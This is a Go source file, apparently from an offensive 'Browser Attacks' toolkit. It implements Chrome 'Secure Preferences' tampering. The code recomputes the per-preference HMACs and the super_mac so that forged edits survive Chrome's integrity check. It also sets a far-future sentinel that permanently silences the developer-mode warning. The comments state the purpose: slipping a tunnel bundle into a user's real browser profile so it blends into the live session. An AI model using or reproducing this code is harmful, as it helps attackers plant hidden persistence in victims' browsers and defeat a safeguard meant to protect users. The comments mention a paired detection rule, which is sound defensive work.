package tunnel

// Chrome/Chromium "Secure Preferences" tampering primitives — a clean-room Go
// port of the technique from SilentChrome-BOF (github.com/ChoiSG/SilentChrome-BOF,
// no license granted → NOT vendored; only the technique is reimplemented here).
//
// Chrome protects a subset of its preferences with an HMAC ("MAC") per tracked
// pref plus a "super_mac" over the whole MAC dictionary
// (Chromium: chrome/browser/prefs/pref_hash_calculator.cc, PrefHashCalculator).
// If you edit a tracked pref in "Secure Preferences" without recomputing its MAC
// and the super_mac, Chrome detects the tampering on next launch and RESETS the
// value. To make an edit stick you must recompute both.
//
// We use this for exactly one benign-looking purpose in the Browser Attacks
// toolkit: enabling Isolated-Web-App dev mode / installing the ligolo-iwa bundle
// into a REAL Chrome profile and suppressing the developer-mode warning bubble
// (dev_mode_warning_snooze_end_time), so the tunnel blends into the user's live
// browser session instead of a throwaway window.
//
// ── HONEST REST-GAP ─────────────────────────────────────────────────────────
// The HMAC seed is the crux. Chromium builds use an EMPTY seed (works out of the
// box). Official *Google Chrome* builds use a proprietary 64-byte seed compiled
// into the binary that we do NOT ship (it is version-specific and not ours to
// distribute). Without the correct seed, MACs computed here will be rejected by
// Google Chrome and the tracked edit will be reset. The operator must supply the
// extracted seed via PrefHashConfig.Seed for the `real` profile mode to persist
// on Google Chrome. The crypto below is exact and unit-tested; the seed is the
// only unverifiable input. See detection/sigma/browser_secure_prefs.yml for the
// paired detection.
//
// device_id: legacy profiles use "" ; device-bound MACs use a per-machine id
// (on Windows the machine SID). Also operator-supplied when needed.

import (
	"bytes"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
)

// DefaultProfileName is Chrome's first/default profile directory name.
const DefaultProfileName = "Default"

// DevModeWarningSnoozeSentinel is the far-future timestamp (µs since epoch, as a
// string) SilentChrome uses to suppress the extensions developer-mode warning.
// Chrome compares now() against this; a value this large snoozes it "forever".
const DevModeWarningSnoozeSentinel = "99999999998000000"

// PrefHashConfig carries the two machine-specific inputs to Chrome's pref MAC.
// Both default to "" (correct for Chromium / legacy profiles). For Google Chrome
// the operator must supply Seed (see the rest-gap note above).
type PrefHashConfig struct {
	Seed     []byte // HMAC key; empty for Chromium, proprietary 64 bytes for Google Chrome
	DeviceID string // "" for legacy, machine SID for device-bound MACs
}

// prefMAC mirrors Chromium's PrefHashCalculator::Calculate:
//
//	HexEncodeUpper( HMAC_SHA256(seed, deviceID + path + jsonwriter(value)) )
//
// value is serialized exactly as base::JSONWriter would (compact, sorted keys,
// no HTML escaping). A nil value contributes nothing (message = deviceID+path),
// matching Chromium's behavior when the pref is absent.
func (c PrefHashConfig) prefMAC(path string, value interface{}) (string, error) {
	var msg bytes.Buffer
	msg.WriteString(c.DeviceID)
	msg.WriteString(path)
	if value != nil {
		enc, err := chromeJSON(value)
		if err != nil {
			return "", err
		}
		msg.Write(enc)
	}
	mac := hmac.New(sha256.New, c.Seed)
	mac.Write(msg.Bytes())
	return strings.ToUpper(fmt.Sprintf("%x", mac.Sum(nil))), nil
}

// superMAC mirrors the store-level MAC over the entire "macs" dictionary:
// PrefHashCalculator::Calculate("", macsDict).
func (c PrefHashConfig) superMAC(macs interface{}) (string, error) {
	return c.prefMAC("", macs)
}

// chromeJSON serializes v the way base::JSONWriter does: compact, no HTML
// escaping. Go's encoding/json already emits object keys in sorted order, which
// matches Chromium's base::Value::Dict (sorted, flat_map-backed) iteration — so
// MAC messages line up byte-for-byte for the pref shapes we touch. Unicode
// escaping edge cases are a documented possibility (see rest-gap note).
func chromeJSON(v interface{}) ([]byte, error) {
	var buf bytes.Buffer
	enc := json.NewEncoder(&buf)
	enc.SetEscapeHTML(false)
	if err := enc.Encode(v); err != nil {
		return nil, err
	}
	// json.Encoder.Encode appends a trailing newline; JSONWriter does not.
	return bytes.TrimRight(buf.Bytes(), "\n"), nil
}

// ProfilePaths resolves the per-profile Preferences / Secure Preferences files.
// profileName defaults to "Default" when empty.
func ProfilePaths(userDataDir, profileName string) (prefs, securePrefs string) {
	if profileName == "" {
		profileName = DefaultProfileName
	}
	dir := filepath.Join(userDataDir, profileName)
	return filepath.Join(dir, "Preferences"), filepath.Join(dir, "Secure Preferences")
}

// getPath walks a nested map by dotted path, returning the value and whether it
// existed. It does NOT create intermediate maps.
func getPath(root map[string]interface{}, dotted string) (interface{}, bool) {
	parts := strings.Split(dotted, ".")
	var cur interface{} = root
	for _, p := range parts {
		m, ok := cur.(map[string]interface{})
		if !ok {
			return nil, false
		}
		cur, ok = m[p]
		if !ok {
			return nil, false
		}
	}
	return cur, true
}

// setPath sets a nested value by dotted path, creating intermediate maps.
func setPath(root map[string]interface{}, dotted string, value interface{}) {
	parts := strings.Split(dotted, ".")
	cur := root
	for i, p := range parts {
		if i == len(parts)-1 {
			cur[p] = value
			return
		}
		next, ok := cur[p].(map[string]interface{})
		if !ok {
			next = make(map[string]interface{})
			cur[p] = next
		}
		cur = next
	}
}

// SetTrackedPref sets a tracked preference in an already-parsed Secure Preferences
// document and recomputes BOTH its per-pref MAC (under protection.macs.<path>)
// and the store-wide super_mac, so Chrome accepts the edit instead of resetting
// it. `path` is the dotted pref path (e.g. "extensions.ui.developer_mode").
//
// Returns an error only on serialization failure; callers persist the doc.
func (c PrefHashConfig) SetTrackedPref(doc map[string]interface{}, path string, value interface{}) error {
	// 1. Set the actual preference value.
	setPath(doc, path, value)

	// 2. Recompute this pref's MAC and store it under protection.macs.<path>.
	mac, err := c.prefMAC(path, value)
	if err != nil {
		return err
	}
	setPath(doc, "protection.macs."+path, mac)

	// 3. Recompute the super_mac over the whole macs dictionary.
	macsVal, _ := getPath(doc, "protection.macs")
	superMac, err := c.superMAC(macsVal)
	if err != nil {
		return err
	}
	setPath(doc, "protection.super_mac", superMac)
	return nil
}

// SnoozeDevModeWarning sets the developer-mode warning snooze in a parsed
// Preferences (NOT Secure Preferences) document to the far-future sentinel. In
// practice Chrome stores this under "extensions.ui.dev_mode_warning_snooze_end_time";
// the caller decides whether it also needs a tracked-MAC (some Chrome versions
// track it, some don't — when in doubt, apply via SetTrackedPref on Secure
// Preferences as well).
func SnoozeDevModeWarning(prefsDoc map[string]interface{}) {
	setPath(prefsDoc, "extensions.ui.dev_mode_warning_snooze_end_time", DevModeWarningSnoozeSentinel)
}

// readJSONFile parses a JSON file into a generic map.
func readJSONFile(path string) (map[string]interface{}, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	var doc map[string]interface{}
	if err := json.Unmarshal(data, &doc); err != nil {
		return nil, fmt.Errorf("parse %s: %w", filepath.Base(path), err)
	}
	return doc, nil
}

// writeJSONFile writes doc back compactly (Chrome rewrites compact anyway).
func writeJSONFile(path string, doc map[string]interface{}) error {
	out, err := chromeJSON(doc)
	if err != nil {
		return err
	}
	return os.WriteFile(path, out, 0600)
}
